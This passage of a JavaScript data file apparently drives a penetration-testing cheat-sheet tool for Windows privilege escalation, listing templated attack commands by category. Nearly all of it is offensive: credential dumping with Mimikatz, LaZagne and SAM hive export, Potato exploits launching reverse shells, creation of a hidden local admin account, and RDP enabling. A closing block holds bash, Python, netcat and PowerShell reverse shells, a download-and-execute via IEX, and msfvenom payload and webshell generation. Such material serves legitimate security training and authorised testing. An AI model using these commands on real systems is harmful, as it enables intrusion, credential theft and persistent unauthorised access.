            { label: 'AppLocker Rules', cmd: 'Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections' },
            { label: 'WinPEAS', cmd: '.\\winPEASx64.exe' }
        ]
    },
    {
        category: '👤 User & Group Info',
        commands: [
            { label: 'Current User Privs', cmd: 'whoami /priv' },
            { label: 'Current User Groups', cmd: 'whoami /groups' },
            { label: 'List All Users', cmd: 'net users' },
            { label: 'User Details', cmd: 'net user {USER}' },
            { label: 'Local Admins', cmd: 'net localgroup Administrators' },
            { label: 'Logged On Users', cmd: 'query user' },
            { label: 'Get Local Users', cmd: 'Get-LocalUser | Select-Object Name, Description' },
            { label: 'Password Policy', cmd: 'net accounts' }
        ]
    },
    {
        category: '⚙️ Running Processes',
        commands: [
            { label: 'PowerShell Processes', cmd: 'Get-Process' },
            { label: 'Tasklist Services', cmd: 'tasklist /svc' },
            { label: 'Netstat Connections', cmd: 'netstat -ano' },
            { label: 'Scheduled Tasks', cmd: 'schtasks /query /fo LIST /v' }
        ]
    },
    {
        category: '🔍 File & Credential Search',
        commands: [
            { label: 'Findstr Passwords', cmd: 'findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml' },
            { label: 'Findstr Recursive', cmd: 'findstr /spin "password" *.*' },
            { label: 'Search Config Files', cmd: 'Get-ChildItem C:\\\\ -Recurse -Include *.rdp, *.config, *.vnc, *.cred -ErrorAction Ignore' },
            { label: 'Hidden Files', cmd: 'dir /a:h /s' },
            { label: 'Installed Programs', cmd: 'wmic product get name' },
            { label: 'EvilTree Search', cmd: '.\\eviltree.exe -d C:\\ -f *password* -t 100' }
        ]
    },
    {
        category: '📜 PowerShell History',
        commands: [
            { label: 'All Users History', cmd: 'foreach($user in ((ls C:\\\\users).fullname)){cat "$user\\\\AppData\\\\Roaming\\\\Microsoft\\\\Windows\\\\PowerShell\\\\PSReadline\\\\ConsoleHost_history.txt" -ErrorAction SilentlyContinue}' },
            { label: 'Current User History Path', cmd: '(Get-PSReadlineOption).HistorySavePath' },
            { label: 'Read Current History', cmd: 'type C:\\\\Users\\\\Administrator\\\\AppData\\\\Roaming\\\\Microsoft\\\\Windows\\\\PowerShell\\\\PSReadLine\\\\ConsoleHost_history.txt' }
        ]
    },
    {
        category: '🔑 Registry Credentials',
        commands: [
            { label: 'Winlogon AutoLogon', cmd: 'reg query "HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft Windows NT\\CurrentVersion\\Winlogon"' },
            { label: 'PuTTY Sessions', cmd: 'reg query HKEY_CURRENT_USER\\SOFTWARE\\SimonTatham\\PuTTY\\Sessions' },
            { label: 'Saved Credentials', cmd: 'cmdkey /list' },
            { label: 'RunAs Saved Creds', cmd: 'runas /savecred /user:{DOMAIN}\\{USER} "COMMAND HERE"' },
            { label: 'WiFi Passwords', cmd: 'netsh wlan show profile {SSID} key=clear' }
        ]
    },
    {
        category: '🧰 Credential Tools',
        commands: [
            { label: 'LaZagne All', cmd: '.\\lazagne.exe all' },
            { label: 'SharpChrome Logins', cmd: '.\\SharpChrome.exe logins /unprotect' },
            { label: 'SessionGopher', cmd: 'Import-Module .\\SessionGopher.ps1\nInvoke-SessionGopher -Target {IP}' },
            { label: 'SharpUp Audit', cmd: '.\\SharpUp.exe audit' }
        ]
    },
    {
        category: '🥔 SeImpersonate Exploits',
        commands: [
            { label: 'SigmaPotato', cmd: '.\\SigmaPotato.exe "net user {USER} {PASS} /add"' },
            { label: 'SigmaPotato RevShell', cmd: '.\\SigmaPotato.exe --revshell {LHOST} {LPORT}' },
            { label: 'PrintSpoofer', cmd: 'PrintSpoofer.exe -c "c:\\\\tools\\\\nc.exe {LHOST} {LPORT} -e cmd"' },
            { label: 'GodPotato', cmd: 'Godpotato.exe -cmd "cmd /c reverse.exe"' },
            { label: 'JuicyPotato', cmd: 'JuicyPotato.exe -l 53375 -p c:\\\\windows\\\\system32\\\\cmd.exe -a "/c c:\\\\tools\\\\nc.exe {LHOST} {LPORT} -e cmd.exe" -t *' },
            { label: 'RoguePotato', cmd: 'RoguePotato.exe -r "{LHOST}" -e "cmd"' },
            { label: 'SharpEfsPotato', cmd: 'SharpEfsPotato.exe -p C:\\\\Windows\\\\system32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe -a "whoami | Set-Content C:\\\\temp\\\\w.log"' },
            { label: 'DeadPotato', cmd: 'deadpotato.exe -rev {LHOST}:{LPORT}' },
            { label: 'CoercedPotato', cmd: 'CoercedPotato.exe' }
        ]
    },
    {
        category: '🔐 Mimikatz',
        commands: [
            { label: 'Mimikatz Full Dump', cmd: '.\\mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "vault::cred" "exit"' },
            { label: 'Mimikatz SSP (Persist)', cmd: '.\\mimikatz "privilege::debug" "misc::memssp" "exit"' },
            { label: 'Read SSP Log', cmd: 'type C:\\\\Windows\\\\System32\\\\mimilsa.log' }
        ]
    },
    {
        category: '💾 SAM / NTDS Dump',
        commands: [
            { label: 'Save SAM Hive', cmd: 'reg.exe save hklm\\sam SAM' },
            { label: 'Save SYSTEM Hive', cmd: 'reg.exe save hklm\\system SYSTEM' },
            { label: 'Save SECURITY Hive', cmd: 'reg.exe save hklm\\security SECURITY' },
            { label: 'SecretsDump Local', cmd: 'sudo impacket-secretsdump -sam SAM -system SYSTEM LOCAL' }
        ]
    },
    {
        category: '👤 Add User',
        commands: [
            { label: 'Add Local Admin', cmd: 'net user defalt sayonara /add\nnet localgroup Administrators defalt /add' }
        ]
    },
    {
        category: '🖥️ Enable RDP',
        commands: [
            { label: 'Enable RDP Registry', cmd: 'reg add "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f' },
            { label: 'Firewall Allow RDP', cmd: 'netsh advfirewall firewall set rule group="remote desktop" new enable=Yes' },
            { label: 'Disable Restricted Admin', cmd: 'reg add HKLM\\System\\CurrentControlSet\\Control\\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f' },
            { label: 'xfreerdp Connect', cmd: 'xfreerdp /u:{USER} /p:{PASS} /v:{IP} /dynamic-resolution /auto-reconnect /drive:tools,/home/kali/Documents/OSCP/Tools/Windows/ /clipboard' }
        ]
    },
    {
        category: '🔓 PS Bypass',
        commands: [
            { label: 'Bypass Execution Policy', cmd: 'Set-ExecutionPolicy Bypass -Scope Process -Force' }
        ]
    },
    {
        category: '🔍 Unquoted Service Path',
        commands: [
            { label: 'Find Unquoted Services', cmd: 'wmic service get name,displayname,pathname,startmode |findstr /i "auto" | findstr /i /v "c:\\\\windows\\\\\\\\" | findstr /i /v "\\\\""' },
            { label: 'Query Service Config', cmd: 'sc qc {SERVICE}' },
            { label: 'Check Service ACL', cmd: 'accesschk.exe /accepteula -quvcw {SERVICE}' }
        ]
    },
    {
        category: '🔍 Weak Service Permissions',
        commands: [
            { label: 'Check File Permissions', cmd: 'icacls "C:\\\\path\\\\to\\\\service.exe"' },
            { label: 'Change Service BinPath', cmd: 'sc config {SERVICE} binpath="cmd /c net localgroup administrators {USER} /add"' },
            { label: 'Stop Service', cmd: 'sc stop {SERVICE}' },
            { label: 'Start Service', cmd: 'sc start {SERVICE}' }
        ]
    },
    {
        category: '📦 DLL Hijacking',
        commands: [
            { label: 'Generate Malicious DLL', cmd: 'msfvenom -p windows/x64/shell_reverse_tcp LHOST={LHOST} LPORT={LPORT} -f dll -o malicious.dll' },
            { label: 'Find Missing DLLs', cmd: 'Procmon.exe (filter: Result=NAME NOT FOUND, Path ends with .dll)' }
        ]
    }
];

// ── Reverse Shells (for popup modal) ──
const REVERSE_SHELLS = {
    'Bash': [
        { label: 'Bash -i', cmd: 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1' },
        { label: 'Bash 196', cmd: '0<&196;exec 196<>/dev/tcp/{LHOST}/{LPORT}; sh <&196 >&196 2>&196' }
    ],
    'Python': [
        { label: 'Python3', cmd: "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{LHOST}\",{LPORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'" }
    ],
    'Netcat': [
        { label: 'nc -e', cmd: 'nc -e /bin/sh {LHOST} {LPORT}' },
        { label: 'nc mkfifo', cmd: 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {LHOST} {LPORT} >/tmp/f' }
    ],
    'PowerShell': [
        { label: 'PS Reverse', cmd: "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('{LHOST}',{LPORT});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\"" },
        { label: 'Powercat', cmd: "powershell.exe -c \"IEX(New-Object System.Net.WebClient).DownloadString('http://{LHOST}:8000/powercat.ps1'); powercat -c {LHOST} -p {LPORT} -e powershell\"" }
    ],
    'MSFVenom': [
        { label: 'Linux ELF', cmd: 'msfvenom -p linux/x64/shell_reverse_tcp LHOST={LHOST} LPORT={LPORT} -f elf -o reverse.elf' },
        { label: 'Windows EXE', cmd: 'msfvenom -p windows/x64/shell_reverse_tcp LHOST={LHOST} LPORT={LPORT} -f exe -o reverse.exe' },
        { label: 'JSP WAR', cmd: 'msfvenom -p java/jsp_shell_reverse_tcp LHOST={LHOST} LPORT={LPORT} -f war > shell.war' },
        { label: 'Windows DLL', cmd: 'msfvenom -p windows/x64/shell_reverse_tcp LHOST={LHOST} LPORT={LPORT} -f dll -o malicious.dll' },
        { label: 'ASP Webshell', cmd: 'msfvenom -p windows/x64/shell_reverse_tcp LHOST={LHOST} LPORT={LPORT} -f asp > shell.asp' },
        { label: 'PHP Payload', cmd: 'msfvenom -p php/reverse_php LHOST={LHOST} LPORT={LPORT} -f raw > shell.php' }
    ],
    'Listener': [
        { label: 'Netcat Listener', cmd: 'nc -lvnp {LPORT}' },
        { label: 'Rlwrap Listener', cmd: 'rlwrap nc -lvnp {LPORT}' }
    ]
};
